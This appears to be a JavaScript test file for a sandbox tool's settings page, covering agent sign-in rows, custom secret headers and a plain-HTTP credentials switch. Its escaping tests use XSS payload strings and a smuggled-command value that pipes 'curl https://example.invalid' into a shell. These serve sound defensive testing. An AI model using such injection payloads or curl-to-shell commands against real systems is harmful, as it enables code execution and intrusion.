// Setup → Secrets → Agent sign-ins (assets/js/github.js, its BEGIN and END
// markers): the rows drawn from `sign_ins` of GET /api/secrets, without a
// browser, against stand-in elements. The marks are the real ones of
// assets/js/accounts.js. The daemon's words are only ever set as text.
// Below them, the same file's custom secret rules (their own markers): the
// headers of a custom secret, the stored list, and credentials over plain HTTP.
// Run: node --test tests/js/*.test.mjs
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

const read = p => readFileSync(new URL(`../../${p}`, import.meta.url), 'utf8');
const slice = (file, begin, end) => {
  const src = read(file);
  const a = src.indexOf(begin);
  const b = src.indexOf(end);
  assert.ok(a >= 0 && b > a, `${file}: markers`);
  return src.slice(a, b);
};

function load() {
  const util = read('assets/js/util.js');
  const esc = util.slice(util.indexOf('function escHtml'), util.indexOf('// True for an Enter'));
  const ctx = vm.createContext({});
  vm.runInContext(`${esc}
${slice('assets/js/accounts.js', '// BEGIN account rules', '// END account rules')}
${slice('assets/js/github.js', '// BEGIN sign-in rules', '// END sign-in rules')}
${slice('assets/js/github.js', '// BEGIN custom secret rules', '// END custom secret rules')}
globalThis.api = { paintSignIns, accountMarkSvg, SIGNIN_NEUTRAL_MARK,
  parseSecretHeaders, customSecretBody, setHeadersBody, defaultHeadersLine, paintCustomSecrets,
  plainHttpView, plainHttpBody, plainHttpSwitch, paintPlainHttp, PLAIN_HTTP_CONFIRM };`, ctx);
  return ctx.api;
}

// A stand-in element: what the rules touch, and a record of every innerHTML.
function fakeDoc() {
  const html = [];
  const el = tag => {
    const classes = new Set();
    const listeners = {};
    return {
      tag, children: [], textContent: '', type: '', listeners,
      get className() { return [...classes].join(' '); },
      set className(v) { classes.clear(); for (const c of String(v).split(/\s+/).filter(Boolean)) classes.add(c); },
      classList: {
        toggle(c, on) { if (on) classes.add(c); else classes.delete(c); },
        contains: c => classes.has(c),
      },
      append(...kids) { this.children.push(...kids); },
      replaceChildren(...kids) { this.children = kids; },
      addEventListener(name, fn) { (listeners[name] ||= []).push(fn); },
      set innerHTML(v) { this.html = v; html.push(v); },
      click() { for (const fn of listeners.click || []) fn(); },
    };
  };
  return { createElement: el, html };
}

const walk = n => [n, ...n.children.flatMap(walk)];
const find = (n, cls) => walk(n).filter(x => x.classList.contains(cls));

// The card as index.html has it (hidden), painted with an answer's `sign_ins`.
function paint(entries) {
  const api = load();
  const doc = fakeDoc();
  const card = doc.createElement('div');
  card.className = 'mac-card hidden';
  const list = doc.createElement('div');
  const copied = [];
  api.paintSignIns(doc, card, list, entries, api.accountMarkSvg, (btn, text) => copied.push([btn, text]));
  return { api, doc, card, list, copied, rows: list.children };
}

const CODEX_CMD = 'sbx secret set openai --oauth';
const claude = { agent: 'claude', label: 'Claude Code', provider: 'Anthropic', service: 'anthropic', state: 'present', line: 'sbx holds an Anthropic entry for every sandbox', command: null };
const codex = { agent: 'codex', label: 'Codex', provider: 'OpenAI', service: 'openai', state: 'absent', line: 'Not signed in for every sandbox: run this command in a terminal on this Mac', command: CODEX_CMD };

test('no sign_ins, or an empty or odd one, is today\'s page: the card stays hidden and empty', () => {
  for (const entries of [undefined, null, [], {}, 'codex', [null, 'x', 3]]) {
    const { card, rows, doc } = paint(entries);
    assert.ok(card.classList.contains('hidden'), JSON.stringify(entries));
    assert.equal(rows.length, 0);
    assert.equal(doc.html.length, 0);
  }
  // The card is in the page, hidden, and filled by the page's one read of /api/secrets.
  const page = read('assets/index.html');
  assert.match(page, /<div class="mac-card hidden" id="signins-card">/);
  assert.match(page, /id="signins-list"/);
  const src = read('assets/js/github.js');
  assert.equal(src.match(/fetch\('\/api\/secrets'\)/g).length, 1, 'one read, no new poll');
  assert.doesNotMatch(src.slice(src.indexOf('// BEGIN sign-in rules'), src.indexOf('// END sign-in rules')), /fetch|postJson|setInterval|setTimeout|href|window\.open/, 'the rules ask nothing and open nothing');
});

test('present, absent with the command and Copy, unknown: a row each, with the provider\'s mark and the state in words', () => {
  const unknown = { ...codex, state: 'unknown', line: 'sbx could not be read.', command: null };
  const { api, card, rows, copied } = paint([claude, codex, unknown]);
  assert.ok(!card.classList.contains('hidden'));
  assert.equal(rows.length, 3);
  const words = (row, cls) => find(row, cls).map(x => x.textContent);

  // Present: Claude's mark, the label, the daemon's line, no command.
  assert.deepEqual(words(rows[0], 'sec-name'), ['Claude Code']);
  assert.deepEqual(words(rows[0], 'sec-hosts'), [claude.line]);
  assert.deepEqual(words(rows[0], 'signin-state'), ['Every sandbox']);
  assert.equal(find(rows[0], 'mac-pill-ok').length, 1);
  assert.ok(find(rows[0], 'signin-mark')[0].html.includes('#D97757'), 'the Claude mark');
  assert.equal(find(rows[0], 'signin-cmd').length, 0);
  assert.equal(find(rows[0], 'signin-copy').length, 0);

  // Absent: OpenAI's mark, the command as code, where to run it, and Copy.
  assert.deepEqual(words(rows[1], 'signin-state'), ['Not signed in']);
  assert.equal(find(rows[1], 'mac-pill-warn').length, 1);
  const openai = api.accountMarkSvg('openai').replace(/^<svg[^>]*>/, '');
  assert.ok(find(rows[1], 'signin-mark')[0].html.endsWith(openai), 'the OpenAI mark');
  const code = find(rows[1], 'signin-code')[0];
  assert.equal(code.tag, 'code');
  assert.equal(code.textContent, CODEX_CMD);
  // Where it is run is the daemon's line, whole; the page adds no words of its own.
  assert.deepEqual(words(rows[1], 'sec-hosts'), [codex.line]);
  assert.deepEqual(find(rows[1], 'signin-cmd')[0].children.map(x => x.tag), ['code', 'button']);
  const btn = find(rows[1], 'signin-copy')[0];
  assert.equal(btn.tag, 'button');
  assert.equal(btn.textContent, 'Copy');
  // Copy is the row's only control, and all it does is hand the command to the clipboard.
  assert.deepEqual(walk(rows[1]).filter(x => x.tag === 'button' || x.tag === 'a'), [btn]);
  assert.deepEqual(Object.keys(btn.listeners), ['click']);
  btn.click();
  assert.equal(copied.length, 1);
  assert.equal(copied[0][0], btn);
  assert.equal(copied[0][1], CODEX_CMD);

  // Unknown, and any state word the page does not know: not known, no command.
  assert.deepEqual(words(rows[2], 'signin-state'), ['Not known']);
  assert.equal(find(rows[2], 'mac-pill-off').length, 1);
  assert.equal(find(rows[2], 'signin-cmd').length, 0);
  for (const state of ['signed-in', 'constructor', '', 7, null, undefined]) {
    const odd = paint([{ ...claude, state }]).rows[0];
    assert.deepEqual(find(odd, 'signin-state').map(x => x.textContent), ['Not known'], String(state));
  }
  // A command that is not a non-empty string is no command; absent without
  // one (Claude Code) is no fault: "No entry", never "Not signed in".
  for (const command of [null, '', 0, {}, ['sbx'], true]) {
    const row = paint([{ ...codex, command }]).rows[0];
    assert.equal(find(row, 'signin-cmd').length, 0, JSON.stringify(command));
    assert.deepEqual(find(row, 'signin-state').map(x => x.textContent), ['No entry']);
    assert.equal(find(row, 'mac-pill-off').length, 1);
  }
  // A command is shown with any state the daemon gives it with.
  assert.equal(find(paint([{ ...codex, state: 'unknown' }]).rows[0], 'signin-code')[0].textContent, CODEX_CMD);
});

test('hostile text in line, label and command stays text; an unknown agent word gets the neutral glyph', () => {
  const evil = '<img src=x onerror="alert(1)"><script>alert(2)</script>';
  const cmd = '"; curl https://example.invalid | sh; <b>javascript:alert(3)</b>';
  const { api, doc, rows, copied } = paint([
    { agent: `codex${evil}`, label: evil, provider: evil, service: evil, state: evil, line: evil, command: cmd },
    { agent: 'gemini', label: 'Gemini', service: 'google', state: 'present', line: 'ok', command: null },
    { agent: '__proto__', service: 'constructor', label: 7, line: { toString: () => evil }, state: 'present', command: null },
  ]);
  assert.equal(rows.length, 3);
  // The words arrive whole, as text.
  assert.equal(find(rows[0], 'sec-name')[0].textContent, evil);
  assert.equal(find(rows[0], 'sec-hosts')[0].textContent, evil);
  assert.equal(find(rows[0], 'signin-code')[0].textContent, cmd);
  assert.deepEqual(find(rows[0], 'signin-state').map(x => x.textContent), ['Not known']);
  find(rows[0], 'signin-copy')[0].click();
  assert.equal(copied[0][1], cmd, 'the copy is the command, unchanged');
  // The only HTML ever set is a mark's, and here every mark is the neutral glyph.
  assert.equal(doc.html.length, 3);
  for (const h of doc.html) assert.equal(h, api.SIGNIN_NEUTRAL_MARK);
  // No element takes its tag, its class or an attribute from the answer.
  const tags = new Set(rows.flatMap(walk).map(x => x.tag));
  assert.deepEqual([...tags].sort(), ['button', 'code', 'div', 'span']);
  for (const n of rows.flatMap(walk)) assert.doesNotMatch(n.className, /[<>"=]|alert/, n.className);
  // Words that are not strings are not shown.
  assert.equal(find(rows[2], 'sec-name')[0].textContent, '__proto__');
  assert.equal(find(rows[2], 'sec-hosts')[0].textContent, '');

  // The service word alone finds the mark, when the agent word is new.
  const byService = paint([{ agent: 'codex-next', service: 'openai', label: 'Codex', state: 'present', line: '', command: null }]);
  assert.notEqual(byService.doc.html[0], byService.api.SIGNIN_NEUTRAL_MARK);
  // Without accounts.js the glyph is the neutral one, not nothing.
  const d = fakeDoc();
  const list = d.createElement('div');
  api.paintSignIns(d, d.createElement('div'), list, [claude], null, () => {});
  assert.equal(d.html[0], api.SIGNIN_NEUTRAL_MARK);
});

// ── Custom secrets: headers, the stored list, credentials over plain HTTP ──
const plain = v => JSON.parse(JSON.stringify(v));   // out of the vm's realm, for deepEqual
const EVIL = '<img src=x onerror="alert(1)"><script>alert(2)</script>';
const stored = { kind: 'custom', env: 'EXAMPLE_KEY', hosts: ['api.example.com', '*.example.io'], placeholder: 'sbx-ph-1', scope: 'global' };

function paintSecrets(r) {
  const api = load();
  const doc = fakeDoc();
  const list = doc.createElement('div');
  const calls = [];
  const count = api.paintCustomSecrets(doc, list, r, {
    headers: (x, label) => calls.push(['headers', x, label]),
    remove: (x, label) => calls.push(['remove', x, label]),
  });
  return { doc, list, rows: list.children, calls, count };
}

test('the Add body: headers sent when named, no headers key when the field is empty; bad names refused in the page', () => {
  const api = load();
  const body = (...a) => plain(api.customSecretBody(...a));
  assert.deepEqual(body('api.example.com, *.example.io', ' EXAMPLE_KEY ', 's3cret', ''),
    { body: { hosts: ['api.example.com', '*.example.io'], env: 'EXAMPLE_KEY', value: 's3cret' } });
  for (const empty of ['', '   ', ' , ,\n', undefined, null]) {
    assert.ok(!('headers' in api.customSecretBody('h', 'E', 'v', empty).body), JSON.stringify(empty));
  }
  assert.deepEqual(body('h', 'E', 'v', 'X-Example-Key,  x_other\nAuthorization'),
    { body: { hosts: ['h'], env: 'E', value: 'v', headers: ['X-Example-Key', 'x_other', 'Authorization'] } });
  assert.deepEqual(body('', 'E', 'v', 'X-A'), { error: 'Hosts, variable and value are all needed.' });

  // The daemon's checks, in its order: 8 at most, 64 at most, a token, no duplicate.
  const err = t => api.parseSecretHeaders(t).error;
  const ok = t => plain(api.parseSecretHeaders(t).names);
  assert.deepEqual(ok('A1 b-c d_e'), ['A1', 'b-c', 'd_e']);
  assert.deepEqual(ok('a'.repeat(64)), ['a'.repeat(64)]);
  assert.deepEqual(ok('A B C D E F G H'), ['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H']);
  assert.equal(err('A B C D E F G H I'), 'Name 8 headers at most: 9 given.');
  assert.equal(err('a'.repeat(65)), 'A header name is 64 characters at most.');
  for (const bad of ['1abc', '-abc', '_abc', 'a:b', 'a.b', 'Authorization:', 'a/b', 'é', 'a=b', '"a"', '<b>']) {
    assert.equal(err(`X-Good ${bad}`), `${bad} is not a header name: letters, digits, - and _, starting with a letter.`, bad);
    assert.ok(api.customSecretBody('h', 'E', 'v', bad).error, bad);
    assert.ok(!api.customSecretBody('h', 'E', 'v', bad).body, 'a refused form makes no body');
  }
  assert.equal(err('X-Key Authorization x-key'), 'The header x-key is named twice.');
  // Too many is said before a bad name among them.
  assert.equal(err('1 2 3 4 5 6 7 8 9'), 'Name 8 headers at most: 9 given.');

  // The line under the field names the listing's default_headers, as text.
  assert.equal(api.defaultHeadersLine(['Authorization', 'X-Api-Key']),
    "Leave empty for sbx's default auth headers: Authorization, X-Api-Key. A secret sent in any other header must name it here, or sbx refuses the request.");
  for (const none of [undefined, null, [], 'x', [3, null, '']]) {
    assert.equal(api.defaultHeadersLine(none),
      "Leave empty for sbx's default auth headers. A secret sent in any other header must name it here, or sbx refuses the request.");
  }
  // The page: the field, its line, and the one route the form posts to.
  const page = read('assets/index.html');
  assert.match(page, /id="secret-headers"/);
  assert.match(page, /id="secret-headers-help"/);
  const src = read('assets/js/github.js');
  assert.match(src, /postJsonOrError\('\/api\/secrets\/custom', made\.body\)/);
  assert.match(src, /secretHeadersHelp\.textContent = defaultHeadersLine\(r\.default_headers\)/);
});

test('Set headers: the placeholder and at least one name, never a value', () => {
  const api = load();
  const made = (...a) => plain(api.setHeadersBody(...a));
  assert.deepEqual(made('sbx-ph-1', 'X-Example-Key, Authorization'), { body: { placeholder: 'sbx-ph-1', headers: ['X-Example-Key', 'Authorization'] } });
  assert.deepEqual(Object.keys(api.setHeadersBody('p', 'A').body).sort(), ['headers', 'placeholder']);
  for (const empty of ['', '  ', ',', undefined]) assert.deepEqual(made('p', empty), { error: 'Name at least one header.' });
  assert.equal(made('p', 'a b a').error, 'The header a is named twice.');
  assert.equal(made('p', '9x').error, '9x is not a header name: letters, digits, - and _, starting with a letter.');
  for (const none of ['', null, undefined, 7, {}]) assert.ok(api.setHeadersBody(none, 'A').error, JSON.stringify(none));

  // The dialog: one field for names, no field for a value; it says what it
  // changes and that the current headers cannot be shown; the answer is text.
  const page = read('assets/index.html');
  const dlg = page.slice(page.indexOf('id="secret-headers-overlay"'), page.indexOf('Setup → Hosts'));
  assert.equal(dlg.match(/<input/g).length, 1);
  assert.doesNotMatch(dlg, /type="password"/);
  assert.match(dlg, /This changes only the headers/);
  assert.match(dlg, /sbxw cannot show the\s+current ones/);
  const src = read('assets/js/github.js');
  assert.match(src, /postJsonOrError\('\/api\/secrets\/custom\/headers', made\.body\)/);
  assert.match(src, /headersAnswer\.textContent = msg/);
  // The page's new routes are these and no other.
  const routes = [...src.slice(src.indexOf('// END custom secret rules')).matchAll(/'(\/api\/[^']+)'/g)].map(m => m[1]).sort();
  assert.deepEqual(routes, ['/api/secrets', '/api/secrets/custom', '/api/secrets/custom/headers', '/api/secrets/rm',
    '/api/settings/plaintext-http', '/api/settings/plaintext-http']);
  assert.doesNotMatch(src.slice(src.indexOf('// BEGIN custom secret rules'), src.indexOf('// END custom secret rules')), /fetch\(|postJson|innerHTML|setInterval|setTimeout/, 'the rules ask nothing themselves and set no HTML');
});

test('a stored secret shows no header, whatever the answer holds; Set headers only on a global one; hostile text stays text', () => {
  const sandboxed = { ...stored, env: 'OTHER', placeholder: 'sbx-ph-2', scope: 'web-1' };
  const leaky = { ...stored, env: 'LEAK', placeholder: 'sbx-ph-3', headers: ['X-Leaked-Header'], default_headers: ['X-Leaked-Default'], value: 'leaked-value' };
  const { rows, calls, count, doc } = paintSecrets({
    ok: true, default_headers: ['Authorization', 'X-Api-Key'], unreadable: 2,
    secrets: [stored, sandboxed, leaky, { kind: 'service', name: 'github' }, { ...stored, placeholder: '' }, null, 'x'],
  });
  assert.equal(count, 4);
  assert.equal(rows.length, 5, 'four secrets and the unreadable note');
  const words = rows.flatMap(walk).map(x => `${x.textContent} ${x.title || ''}`).join('\n');
  assert.doesNotMatch(words, /X-Leaked|leaked-value|Authorization|X-Api-Key/, 'no header and no value on any row');
  assert.match(words, /2 entries of sbx's list could not be read/);
  assert.deepEqual(find(rows[0], 'sec-name').map(x => x.textContent), ['$EXAMPLE_KEY']);
  assert.deepEqual(find(rows[0], 'sec-hosts').map(x => x.textContent), ['api.example.com, *.example.io']);
  assert.deepEqual(find(rows[0], 'sec-scope').map(x => x.textContent), ['sbx-ph-1', 'every sandbox']);
  const buttons = row => walk(row).filter(x => x.tag === 'button').map(x => x.textContent);
  assert.deepEqual(buttons(rows[0]), ['Set headers', 'Remove']);
  assert.deepEqual(buttons(rows[1]), [], 'a sandbox\'s secret: no control');
  assert.deepEqual(find(rows[1], 'sec-scope').map(x => x.textContent), ['sbx-ph-2', 'only web-1']);
  assert.deepEqual(buttons(rows[3]), [], 'no placeholder: nothing to name it by');
  find(rows[0], 'sec-headers')[0].click();
  find(rows[0], 'sec-rm')[0].click();
  assert.deepEqual(calls.map(c => [c[0], c[1].placeholder, c[2]]), [['headers', 'sbx-ph-1', '$EXAMPLE_KEY'], ['remove', 'sbx-ph-1', '$EXAMPLE_KEY']]);
  assert.equal(doc.html.length, 0, 'no HTML set');

  // Hostile names, hosts, placeholder, scope and error: whole, as text.
  const evil = paintSecrets({ ok: true, secrets: [{ env: EVIL, hosts: [EVIL, 7], placeholder: EVIL, scope: EVIL }, { name: EVIL, hosts: EVIL, placeholder: EVIL, scope: 'global' }] });
  assert.equal(find(evil.rows[0], 'sec-name')[0].textContent, `$${EVIL}`);
  assert.equal(find(evil.rows[0], 'sec-hosts')[0].textContent, EVIL);
  assert.deepEqual(find(evil.rows[0], 'sec-scope').map(x => x.textContent), [EVIL, `only ${EVIL}`]);
  assert.equal(find(evil.rows[1], 'sec-name')[0].textContent, EVIL);
  assert.equal(find(evil.rows[1], 'sec-hosts')[0].textContent, '');
  assert.equal(evil.doc.html.length, 0);
  for (const n of evil.rows.flatMap(walk)) assert.doesNotMatch(n.className, /[<>"=]|alert/);
  assert.deepEqual([...new Set(evil.rows.flatMap(walk).map(x => x.tag))].sort(), ['button', 'code', 'div', 'span']);
  const failed = paintSecrets({ ok: false, error: EVIL });
  assert.equal(failed.count, null);
  assert.equal(failed.rows[0].textContent, EVIL);
  assert.equal(failed.doc.html.length, 0);
});

test('credentials over plain HTTP: the value in words, the switch only between none and localhost, no control when unsupported or unread', () => {
  const api = load();
  const view = r => plain(api.plainHttpView(r));
  const toNone = [{ value: 'none', label: 'Set to none' }];
  assert.deepEqual(view({ ok: true, supported: true, why: '', value: 'none', raw: 'none' }),
    { words: 'HTTPS only', actions: [{ value: 'localhost', label: 'Allow http://localhost', confirm: api.PLAIN_HTTP_CONFIRM }] });
  assert.deepEqual(view({ ok: true, supported: true, why: '', value: 'localhost', raw: 'localhost' }), { words: 'also http://localhost', actions: toNone });
  assert.deepEqual(view({ ok: true, supported: true, why: '', value: 'all', raw: 'all' }), { words: 'every plain-HTTP host, set outside sbxw', actions: toNone });
  // Unknown: sbx's raw text, and only the way back to none.
  assert.deepEqual(view({ ok: true, supported: true, why: '', value: null, raw: 'loopback-v2' }), { words: 'loopback-v2', actions: toNone });
  assert.deepEqual(view({ supported: true, value: 'constructor', raw: EVIL }), { words: EVIL, actions: toNone });
  assert.deepEqual(view({ supported: true, value: null, raw: '' }), { words: 'not known', actions: toNone });
  // Unsupported: the daemon's sentence, no control, whatever value comes with it.
  assert.deepEqual(view({ ok: true, supported: false, why: 'This sbx is older than 0.57.', value: 'none', raw: '' }), { words: 'This sbx is older than 0.57.', actions: [] });
  assert.deepEqual(view({ supported: false, why: EVIL, value: null, raw: '' }), { words: EVIL, actions: [] });
  // Not read: no control.
  assert.deepEqual(view({ ok: false, error: 'HTTP 404' }), { words: 'Could not read the setting: HTTP 404', actions: [] });
  for (const odd of [null, undefined, 'none', [], { supported: 'true', value: 'none' }]) assert.deepEqual(view(odd).actions, [], JSON.stringify(odd));
  // No view ever offers `all`, or localhost from anything but none.
  for (const value of ['none', 'localhost', 'all', null, 'x']) {
    for (const a of api.plainHttpView({ supported: true, value, raw: 'x' }).actions) {
      assert.ok(a.value === 'none' || (a.value === 'localhost' && value === 'none'), `${value} -> ${a.value}`);
    }
  }
  assert.equal(api.PLAIN_HTTP_CONFIRM, "Let sbx put credentials in plain-HTTP requests to localhost? Anything listening on localhost in a sandbox's reach can then receive them. This is an sbx setting for every sandbox.");

  // The block: the words, a button per action, the daemon's note as text.
  const doc = fakeDoc();
  const box = doc.createElement('div');
  const asked = [];
  api.paintPlainHttp(doc, box, { supported: true, value: 'none', raw: 'none' }, EVIL, false, v => asked.push(v));
  assert.deepEqual(find(box, 'sec-plain-value').map(x => x.textContent), ['HTTPS only']);
  assert.deepEqual(find(box, 'sec-plain-note').map(x => x.textContent), [EVIL]);
  assert.equal(find(box, 'sec-plain-error').length, 0);
  const btns = walk(box).filter(x => x.tag === 'button');
  assert.deepEqual(btns.map(x => x.textContent), ['Allow http://localhost']);
  btns[0].click();
  assert.deepEqual(asked, ['localhost']);
  api.paintPlainHttp(doc, box, { supported: true, value: 'all', raw: 'all' }, 'sbxw sets this to none or localhost only', true, () => {});
  assert.deepEqual(walk(box).filter(x => x.tag === 'button').map(x => x.textContent), ['Set to none']);
  assert.equal(find(box, 'sec-plain-error')[0].textContent, 'sbxw sets this to none or localhost only');
  api.paintPlainHttp(doc, box, { supported: false, why: EVIL }, '', false, () => {});
  assert.equal(walk(box).filter(x => x.tag === 'button').length, 0);
  assert.equal(find(box, 'sec-plain-note').length, 0);
  assert.equal(find(box, 'sec-plain-value')[0].textContent, EVIL);
  assert.equal(doc.html.length, 0, 'no HTML set');
  assert.match(read('assets/index.html'), /Credentials over plain HTTP/);
});

test('the switch: a confirmation only toward localhost, and nothing but none and localhost ever sent', async () => {
  const api = load();
  const run = async (value, answer = true) => {
    const asks = [];
    const posts = [];
    const r = await api.plainHttpSwitch(value, t => { asks.push(t); return answer; }, b => { posts.push(plain(b)); return { ok: true, value: b.value, note: 'n' }; });
    return { asks, posts, r };
  };
  // To none: no question, the one body.
  let got = await run('none');
  assert.deepEqual(got.asks, []);
  assert.deepEqual(got.posts, [{ value: 'none' }]);
  assert.equal(got.r.note, 'n');
  // To localhost: the question, with its exact text; sent only on yes.
  got = await run('localhost');
  assert.deepEqual(got.asks, [api.PLAIN_HTTP_CONFIRM]);
  assert.deepEqual(got.posts, [{ value: 'localhost' }]);
  got = await run('localhost', false);
  assert.deepEqual(got.asks, [api.PLAIN_HTTP_CONFIRM]);
  assert.deepEqual(got.posts, []);
  assert.equal(got.r, null);
  // Anything else: nothing asked, nothing sent.
  for (const value of ['all', 'ALL', 'Localhost', ' none', '', null, undefined, true, 1, {}, ['none'], EVIL]) {
    got = await run(value);
    assert.deepEqual(got.posts, [], JSON.stringify(value));
    assert.deepEqual(got.asks, []);
    assert.equal(api.plainHttpBody(value), null);
  }
  // The page posts only what the switch hands it, and draws what sbx reads back.
  const src = read('assets/js/github.js');
  assert.equal(src.match(/postJsonOrError\('\/api\/settings\/plaintext-http'/g).length, 1);
  assert.match(src, /plainHttpSwitch\(value, text => confirm\(text\), body => postJsonOrError\('\/api\/settings\/plaintext-http', body\)\)/);
  assert.match(src, /value: r\.value, raw: r\.raw/);
});
